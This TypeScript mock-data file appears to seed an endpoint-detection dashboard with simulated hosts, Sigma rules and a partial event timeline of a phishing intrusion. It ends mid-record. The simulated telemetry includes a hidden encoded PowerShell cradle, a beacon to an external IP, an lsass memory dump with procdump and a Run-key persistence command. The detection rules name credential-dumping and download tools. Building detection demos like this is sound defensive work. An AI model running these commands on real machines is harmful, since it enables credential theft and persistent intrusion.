import {
  Endpoint,
  SecurityEvent,
  SigmaRule,
  SecurityIncident,
  ForensicEvidence,
  SimulationScenario,
  ProcessNode,
  TimelineEvent
} from '../models/security.models';

export const INITIAL_ENDPOINTS: Endpoint[] = [
  {
    id: 'ep-001',
    hostname: 'WIN-CLIENT-001',
    ipAddress: '10.0.4.15',
    os: 'Windows 11 Pro 23H2 (Build 22631.3296)',
    loggedInUser: 'corp\\j.miller',
    agentStatus: 'At Risk',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: 'Just now (12s ago)',
    riskScore: 84,
    activeIncidentsCount: 2,
    cpuUsage: 48,
    ramUsage: 72,
    diskUsage: 54,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based PC',
      uptime: '4 days, 18 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 12:45:00 UTC'
    },
    runningProcesses: [
      { pid: 4812, ppid: 1024, name: 'WINWORD.EXE', commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\j.miller\\Downloads\\Q3_Financial_Invoice_Update.docx"', cpu: 3.2, memory: '184 MB', user: 'corp\\j.miller', startTime: '10:31:10', isSuspicious: true },
      { pid: 6104, ppid: 4812, name: 'powershell.exe', commandLine: 'powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA...', cpu: 14.5, memory: '92 MB', user: 'corp\\j.miller', startTime: '10:31:12', isSuspicious: true },
      { pid: 7420, ppid: 6104, name: 'cmd.exe', commandLine: 'C:\\Windows\\System32\\cmd.exe /c "C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe"', cpu: 1.1, memory: '12 MB', user: 'corp\\j.miller', startTime: '10:31:16', isSuspicious: true },
      { pid: 8816, ppid: 7420, name: 'update_agent.exe', commandLine: '"C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe" --beacon=198.51.100.42:8443', cpu: 8.4, memory: '34 MB', user: 'corp\\j.miller', startTime: '10:31:17', isSuspicious: true },
      { pid: 1040, ppid: 688, name: 'svchost.exe', commandLine: 'C:\\Windows\\system32\\svchost.exe -k netsvcs -p', cpu: 0.8, memory: '45 MB', user: 'NT AUTHORITY\\SYSTEM', startTime: '06:00:00', isSuspicious: false },
      { pid: 2190, ppid: 840, name: 'explorer.exe', commandLine: 'C:\\Windows\\explorer.exe', cpu: 1.5, memory: '120 MB', user: 'corp\\j.miller', startTime: '08:15:00', isSuspicious: false }
    ],
    networkConnections: [
      { protocol: 'TCP', localAddress: '10.0.4.15', localPort: 49812, remoteAddress: '198.51.100.42', remotePort: 8443, remoteHost: 'cdn-cloudsync-service.net', state: 'ESTABLISHED', pid: 8816, processName: 'update_agent.exe', isSuspicious: true },
      { protocol: 'TCP', localAddress: '10.0.4.15', localPort: 50114, remoteAddress: '13.107.42.16', remotePort: 443, remoteHost: 'outlook.office365.com', state: 'ESTABLISHED', pid: 2190, processName: 'explorer.exe', isSuspicious: false }
    ]
  },
  {
    id: 'ep-002',
    hostname: 'WIN-FINANCE-002',
    ipAddress: '10.0.4.22',
    os: 'Windows 11 Pro 23H2',
    loggedInUser: 'corp\\finance.m',
    agentStatus: 'Online',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: '1 min ago',
    riskScore: 18,
    activeIncidentsCount: 0,
    cpuUsage: 12,
    ramUsage: 45,
    diskUsage: 38,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based PC',
      uptime: '12 days, 4 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 11:30:00 UTC'
    },
    runningProcesses: [
      { pid: 3204, ppid: 840, name: 'EXCEL.EXE', commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE"', cpu: 2.1, memory: '140 MB', user: 'corp\\finance.m', startTime: '09:00:00', isSuspicious: false },
      { pid: 2190, ppid: 840, name: 'explorer.exe', commandLine: 'C:\\Windows\\explorer.exe', cpu: 0.9, memory: '110 MB', user: 'corp\\finance.m', startTime: '08:30:00', isSuspicious: false }
    ],
    networkConnections: [
      { protocol: 'TCP', localAddress: '10.0.4.22', localPort: 52140, remoteAddress: '10.0.1.10', remotePort: 445, remoteHost: 'WIN-SERVER-005', state: 'ESTABLISHED', pid: 3204, processName: 'EXCEL.EXE', isSuspicious: false }
    ]
  },
  {
    id: 'ep-003',
    hostname: 'WIN-ADMIN-003',
    ipAddress: '10.0.2.5',
    os: 'Windows Server 2022 Datacenter',
    loggedInUser: 'corp\\admin.sys',
    agentStatus: 'Under Investigation',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: '30s ago',
    riskScore: 92,
    activeIncidentsCount: 1,
    cpuUsage: 64,
    ramUsage: 81,
    diskUsage: 68,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based Server',
      uptime: '45 days, 12 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 12:00:00 UTC'
    },
    runningProcesses: [
      { pid: 652, ppid: 580, name: 'lsass.exe', commandLine: 'C:\\Windows\\system32\\lsass.exe', cpu: 1.2, memory: '68 MB', user: 'NT AUTHORITY\\SYSTEM', startTime: '00:01:00', isSuspicious: false },
      { pid: 9112, ppid: 4100, name: 'procdump64.exe', commandLine: 'procdump64.exe -ma 652 C:\\Users\\Public\\lsass.dmp', cpu: 18.0, memory: '85 MB', user: 'corp\\admin.sys', startTime: '11:14:22', isSuspicious: true }
    ],
    networkConnections: [
      { protocol: 'TCP', localAddress: '10.0.2.5', localPort: 3389, remoteAddress: '10.0.4.15', remotePort: 51220, remoteHost: 'WIN-CLIENT-001', state: 'ESTABLISHED', pid: 1400, processName: 'svchost.exe', isSuspicious: true }
    ]
  },
  {
    id: 'ep-004',
    hostname: 'WIN-DEV-004',
    ipAddress: '10.0.4.38',
    os: 'Windows 11 Pro 23H2',
    loggedInUser: 'corp\\dev.lead',
    agentStatus: 'Online',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: '2 mins ago',
    riskScore: 25,
    activeIncidentsCount: 0,
    cpuUsage: 35,
    ramUsage: 60,
    diskUsage: 45,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based PC',
      uptime: '2 days, 6 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 10:15:00 UTC'
    },
    runningProcesses: [
      { pid: 5120, ppid: 840, name: 'Code.exe', commandLine: '"C:\\Users\\dev.lead\\AppData\\Local\\Programs\\Microsoft VS Code\\Code.exe"', cpu: 6.2, memory: '420 MB', user: 'corp\\dev.lead', startTime: '09:10:00', isSuspicious: false }
    ],
    networkConnections: [
      { protocol: 'TCP', localAddress: '10.0.4.38', localPort: 53100, remoteAddress: '140.82.121.4', remotePort: 443, remoteHost: 'github.com', state: 'ESTABLISHED', pid: 5120, processName: 'Code.exe', isSuspicious: false }
    ]
  },
  {
    id: 'ep-005',
    hostname: 'WIN-SERVER-005',
    ipAddress: '10.0.1.10',
    os: 'Windows Server 2022 Standard',
    loggedInUser: 'corp\\svc_app',
    agentStatus: 'Online',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: '45s ago',
    riskScore: 12,
    activeIncidentsCount: 0,
    cpuUsage: 22,
    ramUsage: 50,
    diskUsage: 62,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based Server',
      uptime: '82 days, 14 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 12:10:00 UTC'
    },
    runningProcesses: [
      { pid: 1820, ppid: 688, name: 'sqlservr.exe', commandLine: '"C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe"', cpu: 4.8, memory: '2100 MB', user: 'NT SERVICE\\MSSQLSERVER', startTime: '00:02:00', isSuspicious: false }
    ],
    networkConnections: [
      { protocol: 'TCP', localAddress: '10.0.1.10', localPort: 1433, remoteAddress: '0.0.0.0', remotePort: 0, state: 'LISTENING', pid: 1820, processName: 'sqlservr.exe', isSuspicious: false }
    ]
  },
  {
    id: 'ep-006',
    hostname: 'WIN-SEC-006',
    ipAddress: '10.0.2.14',
    os: 'Windows 11 Enterprise 23H2',
    loggedInUser: 'corp\\sec_ops',
    agentStatus: 'Online',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: '20s ago',
    riskScore: 6,
    activeIncidentsCount: 0,
    cpuUsage: 15,
    ramUsage: 40,
    diskUsage: 30,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based PC',
      uptime: '8 days, 10 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 12:30:00 UTC'
    },
    runningProcesses: [],
    networkConnections: []
  },
  {
    id: 'ep-007',
    hostname: 'WIN-HR-007',
    ipAddress: '10.0.4.45',
    os: 'Windows 11 Pro 23H2',
    loggedInUser: 'corp\\hr_lead',
    agentStatus: 'Online',
    agentVersion: 'v2.4.1-rc3',
    lastHeartbeat: '1 min ago',
    riskScore: 8,
    activeIncidentsCount: 0,
    cpuUsage: 10,
    ramUsage: 38,
    diskUsage: 42,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based PC',
      uptime: '5 days, 2 hours',
      sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
      lastScan: '2026-12-22 11:00:00 UTC'
    },
    runningProcesses: [],
    networkConnections: []
  },
  {
    id: 'ep-008',
    hostname: 'WIN-BACKUP-008',
    ipAddress: '10.0.1.25',
    os: 'Windows Server 2022',
    loggedInUser: 'corp\\backup_svc',
    agentStatus: 'Offline',
    agentVersion: 'v2.4.0',
    lastHeartbeat: '3 hours ago',
    riskScore: 32,
    activeIncidentsCount: 0,
    cpuUsage: 0,
    ramUsage: 0,
    diskUsage: 78,
    systemInfo: {
      domain: 'CORP.INTERNAL',
      architecture: 'x64-based Server',
      uptime: 'Unknown (Offline)',
      sysmonVersion: 'Sysmon v15.10',
      lastScan: '2026-12-21 18:00:00 UTC'
    },
    runningProcesses: [],
    networkConnections: []
  },
  // Additional simulated endpoints to total 24 endpoints, 21 online
  ...Array.from({ length: 16 }, (_, i) => {
    const num = (i + 9).toString().padStart(3, '0');
    const isOnline = i !== 4 && i !== 11; // 2 offline out of these 16 -> total 3 offline, 21 online
    return {
      id: `ep-${num}`,
      hostname: `WIN-CORP-${num}`,
      ipAddress: `10.0.4.${60 + i}`,
      os: 'Windows 11 Pro 23H2',
      loggedInUser: `corp\\user.${num}`,
      agentStatus: (isOnline ? 'Online' : 'Offline') as any,
      agentVersion: 'v2.4.1-rc3',
      lastHeartbeat: isOnline ? `${(i * 2) + 5}s ago` : '2 days ago',
      riskScore: Math.floor(Math.random() * 25) + 5,
      activeIncidentsCount: 0,
      cpuUsage: isOnline ? Math.floor(Math.random() * 30) + 10 : 0,
      ramUsage: isOnline ? Math.floor(Math.random() * 40) + 30 : 0,
      diskUsage: Math.floor(Math.random() * 40) + 20,
      systemInfo: {
        domain: 'CORP.INTERNAL',
        architecture: 'x64-based PC',
        uptime: isOnline ? `${i + 2} days, ${i * 3} hours` : 'Offline',
        sysmonVersion: 'Sysmon v15.11 (Schema 4.90)',
        lastScan: '2026-12-22 12:00:00 UTC'
      },
      runningProcesses: [],
      networkConnections: []
    };
  })
];

export const INITIAL_RULES: SigmaRule[] = [
  {
    id: 'rule-001',
    ruleId: 'SIG-WIN-001',
    title: 'Suspicious PowerShell Execution with Hidden Window',
    description: 'Detects execution of PowerShell with suspicious window-hiding and non-interactive execution flags often leveraged by droppers and offensive automation.',
    severity: 'High',
    mitreTechniqueId: 'T1059.001',
    mitreTechniqueName: 'Command and Scripting Interpreter: PowerShell',
    mitreTactic: 'Execution',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 1)',
    status: 'Active',
    triggerCount: 42,
    detectionLogic: `process_creation:
  Image|endswith: '\\powershell.exe'
  CommandLine|contains|all:
    - '-NoP'
    - '-W Hidden'
    - '-NonI'`,
    sigmaYaml: `title: Suspicious PowerShell Execution with Hidden Window
id: 3b64e0a4-e9a5-48b2-b413-52427f71b9f7
status: test
description: Detects suspicious PowerShell flags commonly used in download cradles.
author: Florian Roth, adapted for ARGUS
references:
  - https://attack.mitre.org/techniques/T1059/001/
tags:
  - attack.execution
  - attack.t1059.001
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith:
      - '\\powershell.exe'
      - '\\pwsh.exe'
    CommandLine|contains:
      - ' -W Hidden'
      - ' -w hidden'
      - ' -WindowStyle Hidden'
    CommandLine|contains|all:
      - '-NoP'
      - '-NonI'
  condition: selection
falsepositives:
  - Highly customized legacy deployment scripts
level: high`,
    dateAdded: '2026-01-15',
    tags: ['powershell', 'execution', 'evasion']
  },
  {
    id: 'rule-002',
    ruleId: 'SIG-WIN-002',
    title: 'Base64 Encoded PowerShell Command Execution',
    description: 'Detects the execution of base64 encoded PowerShell commands via the -Enc or -EncodedCommand arguments.',
    severity: 'Critical',
    mitreTechniqueId: 'T1059.001',
    mitreTechniqueName: 'PowerShell: Encoded Command Execution',
    mitreTactic: 'Defense Evasion',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 1)',
    status: 'Active',
    triggerCount: 38,
    detectionLogic: `process_creation:
  Image|endswith: '\\powershell.exe'
  CommandLine|contains:
    - ' -enc '
    - ' -EncodedCommand '
    - ' -e '`,
    sigmaYaml: `title: Base64 Encoded PowerShell Command Execution
id: f4ca2642-127e-41a4-9685-6497ecda03f4
status: stable
description: Detects PowerShell command line utilizing base64 encoding to evade static string inspection.
author: Florian Roth
tags:
  - attack.defense_evasion
  - attack.t1059.001
  - attack.t1027
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains:
      - ' -enc '
      - ' -EncodedCommand '
      - ' -Encoded '
  condition: selection
level: critical`,
    dateAdded: '2026-02-01',
    tags: ['encoded', 'obfuscation', 'evasion']
  },
  {
    id: 'rule-003',
    ruleId: 'SIG-WIN-003',
    title: 'Suspicious Process Injection into Svchost or Notepad',
    description: 'Identifies Sysmon Event ID 8 (CreateRemoteThread) targeting legitimate processes like svchost.exe or notepad.exe from unverified parent executables.',
    severity: 'Critical',
    mitreTechniqueId: 'T1055',
    mitreTechniqueName: 'Process Injection',
    mitreTactic: 'Privilege Escalation',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 8)',
    status: 'Active',
    triggerCount: 19,
    detectionLogic: `create_remote_thread:
  TargetImage|endswith:
    - '\\svchost.exe'
    - '\\notepad.exe'
  SourceImage|contains:
    - '\\AppData\\'
    - '\\Temp\\'`,
    sigmaYaml: `title: Suspicious Process Injection into System Binary
id: b304c107-1b07-4e78-9e12-421b8b8b8d03
status: stable
description: Detects injection of threads into critical system processes.
author: ARGUS Forensics Lab
tags:
  - attack.privilege_escalation
  - attack.t1055
logsource:
  category: create_remote_thread
  product: windows
detection:
  selection:
    TargetImage|endswith:
      - '\\svchost.exe'
      - '\\notepad.exe'
    SourceImage|contains:
      - '\\Temp\\'
      - '\\AppData\\'
  condition: selection
level: critical`,
    dateAdded: '2026-03-10',
    tags: ['injection', 'hollowing', 'sysmon8']
  },
  {
    id: 'rule-004',
    ruleId: 'SIG-WIN-004',
    title: 'Registry Persistence via CurrentVersion Run Keys',
    description: 'Monitors modifications to Windows Registry Run and RunOnce keys which ensure persistent malware execution upon user logon.',
    severity: 'High',
    mitreTechniqueId: 'T1547.001',
    mitreTechniqueName: 'Boot or Logon Autostart Execution: Registry Run Keys',
    mitreTactic: 'Persistence',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 13)',
    status: 'Active',
    triggerCount: 27,
    detectionLogic: `registry_event:
  TargetObject|contains:
    - '\\CurrentVersion\\Run\\'
    - '\\CurrentVersion\\RunOnce\\'
  Details|contains:
    - '\\Temp\\'
    - '\\AppData\\Local\\'`,
    sigmaYaml: `title: Registry Run Key Persistence in Temp Directories
id: c488fbf5-e85d-453a-bbdd-53a5e848cb6d
status: stable
description: Detects persistence mechanisms pointing to non-standard user execution directories.
author: Markus Neis
tags:
  - attack.persistence
  - attack.t1547.001
logsource:
  category: registry_set
  product: windows
detection:
  selection:
    TargetObject|contains:
      - '\\Microsoft\\Windows\\CurrentVersion\\Run\\'
      - '\\Microsoft\\Windows\\CurrentVersion\\RunOnce\\'
    Details|contains:
      - '\\Temp\\'
      - '\\AppData\\Local\\'
  condition: selection
level: high`,
    dateAdded: '2026-02-14',
    tags: ['registry', 'persistence', 'autorun']
  },
  {
    id: 'rule-005',
    ruleId: 'SIG-WIN-005',
    title: 'LSASS Process Memory Access / Credential Dumping',
    description: 'Detects unauthorized process access to Local Security Authority Subsystem Service (lsass.exe) with PROCESS_VM_READ access masks.',
    severity: 'Critical',
    mitreTechniqueId: 'T1003.001',
    mitreTechniqueName: 'OS Credential Dumping: LSASS Memory',
    mitreTactic: 'Credential Access',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 10)',
    status: 'Active',
    triggerCount: 14,
    detectionLogic: `process_access:
  TargetImage|endswith: '\\lsass.exe'
  GrantedAccess: '0x1010' # PROCESS_VM_READ | PROCESS_QUERY_INFORMATION
  SourceImage|contains:
    - 'procdump'
    - 'mimikatz'
    - 'powershell'`,
    sigmaYaml: `title: LSASS Memory Access for Credential Extraction
id: e25fb9d0-2f9a-4c28-98e3-a60216ec7103
status: stable
description: Detects tools attempting to dump LSASS process memory to harvest credentials.
author: Florian Roth
tags:
  - attack.credential_access
  - attack.t1003.001
logsource:
  category: process_access
  product: windows
detection:
  selection:
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess|contains:
      - '0x1010'
      - '0x1F0FFF'
  filter:
    SourceImage|endswith:
      - '\\svchost.exe'
      - '\\csrss.exe'
  condition: selection and not filter
level: critical`,
    dateAdded: '2026-01-20',
    tags: ['credentials', 'lsass', 'procdump']
  },
  {
    id: 'rule-006',
    ruleId: 'SIG-WIN-006',
    title: 'Suspicious Executable Download via Living-Off-The-Land Binary',
    description: 'Detects usage of Windows built-in tools (certutil, bitsadmin, curl) to download binary payloads from external URLs.',
    severity: 'High',
    mitreTechniqueId: 'T1105',
    mitreTechniqueName: 'Ingress Tool Transfer',
    mitreTactic: 'Command and Control',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 1)',
    status: 'Active',
    triggerCount: 31,
    detectionLogic: `process_creation:
  Image|endswith:
    - '\\certutil.exe'
    - '\\bitsadmin.exe'
  CommandLine|contains:
    - '-urlcache'
    - '-split'
    - '/transfer'`,
    sigmaYaml: `title: Ingress Tool Download via Certutil or BITSAdmin
id: 56938a1a-4648-4e86-903a-18e4e9411985
status: test
description: Detects LOTL binaries used for malicious payload staging.
author: ARGUS Project
tags:
  - attack.command_and_control
  - attack.t1105
logsource:
  category: process_creation
  product: windows
detection:
  selection_certutil:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains|all:
      - '-urlcache'
      - '-split'
  selection_bits:
    Image|endswith: '\\bitsadmin.exe'
    CommandLine|contains:
      - '/transfer'
      - '/download'
  condition: selection_certutil or selection_bits
level: high`,
    dateAdded: '2026-02-28',
    tags: ['certutil', 'lotl', 'staging']
  },
  {
    id: 'rule-007',
    ruleId: 'SIG-WIN-007',
    title: 'Unusual Parent-Child Relationship (Office Spawning PowerShell)',
    description: 'Identifies Microsoft Office applications (Word, Excel) spawning scripting interpreters like PowerShell, CMD, or WScript.',
    severity: 'Critical',
    mitreTechniqueId: 'T1204.002',
    mitreTechniqueName: 'User Execution: Malicious File',
    mitreTactic: 'Execution',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 1)',
    status: 'Active',
    triggerCount: 22,
    detectionLogic: `process_creation:
  ParentImage|endswith:
    - '\\WINWORD.EXE'
    - '\\EXCEL.EXE'
  Image|endswith:
    - '\\powershell.exe'
    - '\\cmd.exe'
    - '\\wscript.exe'`,
    sigmaYaml: `title: Microsoft Office Spawning Command Interpreter
id: 438025f7-7022-4219-b003-518413149c40
status: stable
description: Detects macro malware executing interactive shells from Office documents.
author: Olaf Hartong
tags:
  - attack.execution
  - attack.t1204.002
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith:
      - '\\winword.exe'
      - '\\excel.exe'
      - '\\powerpnt.exe'
    Image|endswith:
      - '\\powershell.exe'
      - '\\cmd.exe'
      - '\\cscript.exe'
  condition: selection
level: critical`,
    dateAdded: '2026-01-10',
    tags: ['phishing', 'macro', 'parent_child']
  },
  {
    id: 'rule-008',
    ruleId: 'SIG-WIN-008',
    title: 'Suspicious Scheduled Task Creation via Schtasks.exe',
    description: 'Detects the creation of scheduled tasks executing binaries from temporary or user AppData paths.',
    severity: 'Medium',
    mitreTechniqueId: 'T1053.005',
    mitreTechniqueName: 'Scheduled Task/Job: Scheduled Task',
    mitreTactic: 'Persistence',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 1)',
    status: 'Active',
    triggerCount: 16,
    detectionLogic: `process_creation:
  Image|endswith: '\\schtasks.exe'
  CommandLine|contains|all:
    - '/create'
    - '/tr'
  CommandLine|contains:
    - '\\Temp\\'
    - '\\AppData\\'`,
    sigmaYaml: `title: Scheduled Task Creation Pointing to User Temp Directory
id: 9a34bc12-f432-416a-939e-294025a1e204
status: stable
description: Detects persistence established by schtasks pointing to volatile directories.
author: ARGUS Sigma Rule Dev
tags:
  - attack.persistence
  - attack.t1053.005
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\schtasks.exe'
    CommandLine|contains: '/create'
    CommandLine|contains:
      - '\\AppData\\'
      - '\\Temp\\'
  condition: selection
level: medium`,
    dateAdded: '2026-03-04',
    tags: ['schtasks', 'persistence']
  },
  {
    id: 'rule-009',
    ruleId: 'SIG-WIN-009',
    title: 'Unusual Outbound Network Connection from Command Interpreter',
    description: 'Monitors Sysmon Event 3 (Network Connection) initiated by cmd.exe or powershell.exe to non-standard remote ports.',
    severity: 'High',
    mitreTechniqueId: 'T1071.001',
    mitreTechniqueName: 'Application Layer Protocol: Web Protocols',
    mitreTactic: 'Command and Control',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 3)',
    status: 'Active',
    triggerCount: 29,
    detectionLogic: `network_connection:
  Image|endswith:
    - '\\powershell.exe'
    - '\\cmd.exe'
  DestinationPort:
    - 4444
    - 8080
    - 8443
    - 9001`,
    sigmaYaml: `title: Interactive Shell Initiating Outbound Network Connection
id: 8812e9aa-7821-419b-a78b-30248812ee44
status: test
description: Detects command shells reaching out to external IP addresses.
author: Florian Roth
tags:
  - attack.command_and_control
  - attack.t1071.001
logsource:
  category: network_connection
  product: windows
detection:
  selection:
    Image|endswith:
      - '\\powershell.exe'
      - '\\cmd.exe'
    DestinationPort:
      - 4444
      - 8080
      - 8443
      - 9001
  condition: selection
level: high`,
    dateAdded: '2026-03-12',
    tags: ['c2', 'outbound', 'sysmon3']
  },
  {
    id: 'rule-010',
    ruleId: 'SIG-WIN-010',
    title: 'Suspicious Executable Execution from AppData or Temp Directory',
    description: 'Detects processes launched directly from user Temp or AppData directories matching unsigned threat patterns.',
    severity: 'Medium',
    mitreTechniqueId: 'T1059.003',
    mitreTechniqueName: 'Windows Command Shell',
    mitreTactic: 'Defense Evasion',
    logSource: 'Microsoft-Windows-Sysmon/Operational (EventID: 1)',
    status: 'Active',
    triggerCount: 35,
    detectionLogic: `process_creation:
  Image|contains:
    - '\\AppData\\Local\\Temp\\'
    - '\\Users\\Public\\'
  Image|endswith: '.exe'`,
    sigmaYaml: `title: Process Creation from Volatile User Directory
id: 5e61ca20-7193-41bb-b892-209845ec2180
status: stable
description: Detects execution of binaries dropped in non-standard writable folders.
author: ARGUS Project
tags:
  - attack.defense_evasion
  - attack.t1059.003
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|contains:
      - '\\AppData\\Local\\Temp\\'
      - '\\Users\\Public\\'
    Image|endswith: '.exe'
  condition: selection
level: medium`,
    dateAdded: '2026-02-18',
    tags: ['temp_exec', 'evasion']
  }
];

export const INITIAL_EVENTS: SecurityEvent[] = [
  {
    id: 'evt-1001',
    timestamp: '2026-12-22 10:31:02 UTC',
    eventId: 4624,
    category: 'Authentication',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'lsass.exe',
    processId: 648,
    commandLine: 'C:\\Windows\\system32\\lsass.exe',
    imagePath: 'C:\\Windows\\System32\\lsass.exe',
    user: 'corp\\j.miller',
    severity: 'Informational',
    associatedRuleId: undefined,
    mitreTechniqueId: 'T1078',
    mitreTechniqueName: 'Valid Accounts'
  },
  {
    id: 'evt-1002',
    timestamp: '2026-12-22 10:31:10 UTC',
    eventId: 1,
    category: 'Process Creation',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'WINWORD.EXE',
    processId: 4812,
    parentProcessName: 'explorer.exe',
    parentProcessId: 2190,
    commandLine: '"C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE" "C:\\Users\\j.miller\\Downloads\\Q3_Financial_Invoice_Update.docx"',
    imagePath: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE',
    user: 'corp\\j.miller',
    severity: 'Low',
    associatedRuleId: undefined,
    mitreTechniqueId: 'T1204.002',
    mitreTechniqueName: 'User Execution: Malicious File'
  },
  {
    id: 'evt-1003',
    timestamp: '2026-12-22 10:31:12 UTC',
    eventId: 1,
    category: 'Process Creation',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'powershell.exe',
    processId: 6104,
    parentProcessName: 'WINWORD.EXE',
    parentProcessId: 4812,
    commandLine: 'powershell.exe -NoP -NonI -W Hidden -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAA...',
    imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    user: 'corp\\j.miller',
    severity: 'Critical',
    associatedRuleId: 'rule-007',
    associatedRuleName: 'Unusual Parent-Child Relationship (Office Spawning PowerShell)',
    mitreTechniqueId: 'T1059.001',
    mitreTechniqueName: 'PowerShell: Subprocess Spawning'
  },
  {
    id: 'evt-1004',
    timestamp: '2026-12-22 10:31:14 UTC',
    eventId: 1,
    category: 'PowerShell Execution',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'powershell.exe',
    processId: 6104,
    parentProcessName: 'WINWORD.EXE',
    parentProcessId: 4812,
    commandLine: 'powershell.exe -Enc SQBFAFgA...',
    imagePath: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',
    user: 'corp\\j.miller',
    severity: 'Critical',
    associatedRuleId: 'rule-002',
    associatedRuleName: 'Base64 Encoded PowerShell Command Execution',
    mitreTechniqueId: 'T1027',
    mitreTechniqueName: 'Obfuscated Files or Information'
  },
  {
    id: 'evt-1005',
    timestamp: '2026-12-22 10:31:17 UTC',
    eventId: 11,
    category: 'File Creation',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'powershell.exe',
    processId: 6104,
    commandLine: 'powershell.exe -Enc ... -> Out-File update_agent.exe',
    imagePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
    user: 'corp\\j.miller',
    severity: 'High',
    associatedRuleId: 'rule-010',
    associatedRuleName: 'Suspicious Executable Execution from AppData or Temp Directory',
    mitreTechniqueId: 'T1105',
    mitreTechniqueName: 'Ingress Tool Transfer'
  },
  {
    id: 'evt-1006',
    timestamp: '2026-12-22 10:31:20 UTC',
    eventId: 3,
    category: 'Network Connection',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'update_agent.exe',
    processId: 8816,
    parentProcessName: 'cmd.exe',
    parentProcessId: 7420,
    commandLine: '"C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe" --beacon=198.51.100.42:8443',
    imagePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
    user: 'corp\\j.miller',
    severity: 'Critical',
    associatedRuleId: 'rule-009',
    associatedRuleName: 'Unusual Outbound Network Connection from Command Interpreter',
    mitreTechniqueId: 'T1071.001',
    mitreTechniqueName: 'Web Protocols: C2 Channel'
  },
  {
    id: 'evt-1007',
    timestamp: '2026-12-22 10:31:24 UTC',
    eventId: 13,
    category: 'Registry Modification',
    hostname: 'WIN-CLIENT-001',
    endpointId: 'ep-001',
    processName: 'update_agent.exe',
    processId: 8816,
    commandLine: 'REG ADD HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v WindowsHealthUpdate /t REG_SZ /d C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe /f',
    imagePath: 'C:\\Users\\j.miller\\AppData\\Local\\Temp\\update_agent.exe',
    user: 'corp\\j.miller',
    severity: 'High',
    associatedRuleId: 'rule-004',
    associatedRuleName: 'Registry Persistence via CurrentVersion Run Keys',
    mitreTechniqueId: 'T1547.001',
    mitreTechniqueName: 'Registry Run Keys / Startup Folder'
  },
  {
    id: 'evt-1008',
    timestamp: '2026-12-22 11:14:22 UTC',
    eventId: 10,
